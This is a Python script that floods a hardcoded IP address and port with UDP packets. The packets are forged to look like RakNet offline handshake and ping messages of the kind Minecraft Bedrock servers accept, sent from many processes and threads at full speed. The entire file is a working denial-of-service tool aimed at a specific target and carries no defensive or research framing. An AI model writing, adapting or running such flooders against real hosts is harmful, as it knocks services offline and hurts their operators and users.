import socket, struct, random, time, threading, multiprocessing as mp

TARGET   = "34.0.15.248"
PORT     = 13162
DURATION = 15
PROCS    = 4
THREADS  = 150
MTU      = 1400

MAGIC = bytes([0x00,0xff,0xff,0x00,0xfe,0xfe,0xfe,0xfe,
               0xfd,0xfd,0xfd,0xfd,0x12,0x34,0x56,0x78])

def req1(size):
    p = b'\x05' + MAGIC + b'\x0b'
    return p + b'\x00' * (size - len(p))

def ping():
    return (b'\x01' + struct.pack('>Q', random.getrandbits(64))
            + MAGIC + struct.pack('>Q', random.getrandbits(64)))

def req2():
    return (b'\x07' + MAGIC + b'\x04' + socket.inet_aton(TARGET)
            + struct.pack('>H', PORT) + struct.pack('>H', MTU)
            + struct.pack('>Q', random.getrandbits(64)))

def build():
    r = random.random()
    if r < 0.70:
        return req1(MTU)
    if r < 0.85:
        return req1(random.choice((1200, 900, 576)))
    if r < 0.95:
        return req2()
    return ping()

def flood(tid, end, addr, pkts):
    n = len(pkts)
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 8 * 1024 * 1024)
    sock.setblocking(False)

    send = sock.sendto
    i = (tid * 7919) % n
    local = 0

    while time.time() < end:
        for _ in range(64):
            try:
                send(pkts[i], addr)
                local += 1
                i += 1
                if i >= n:
                    i = 0
            except (BlockingIOError, OSError):
                pass

    return local

def worker(wid, pkts, ret):
    end  = time.time() + DURATION
    addr = (TARGET, PORT)
    base = wid * THREADS

    ts = [threading.Thread(target=flood, args=(base + t, end, addr, pkts), daemon=True)
          for t in range(THREADS)]
    for t in ts:
        t.start()
    for t in ts:
        t.join()

    with ret.get_lock():
        ret.value += sum(1 for t in ts)

if __name__ == "__main__":
    PKTS = [build() for _ in range(12000)]
    ret  = mp.Value("L", 0)

    print(f"[*] {TARGET}:{PORT} | {PROCS}p x {THREADS}t | {MTU}B | {DURATION}s", flush=True)

    ps = [mp.Process(target=worker, args=(w, PKTS, ret)) for w in range(PROCS)]
    for p in ps:
        p.start()
    for p in ps:
        p.join()

    print(f"[*] done — {ret.value:,}", flush=True)
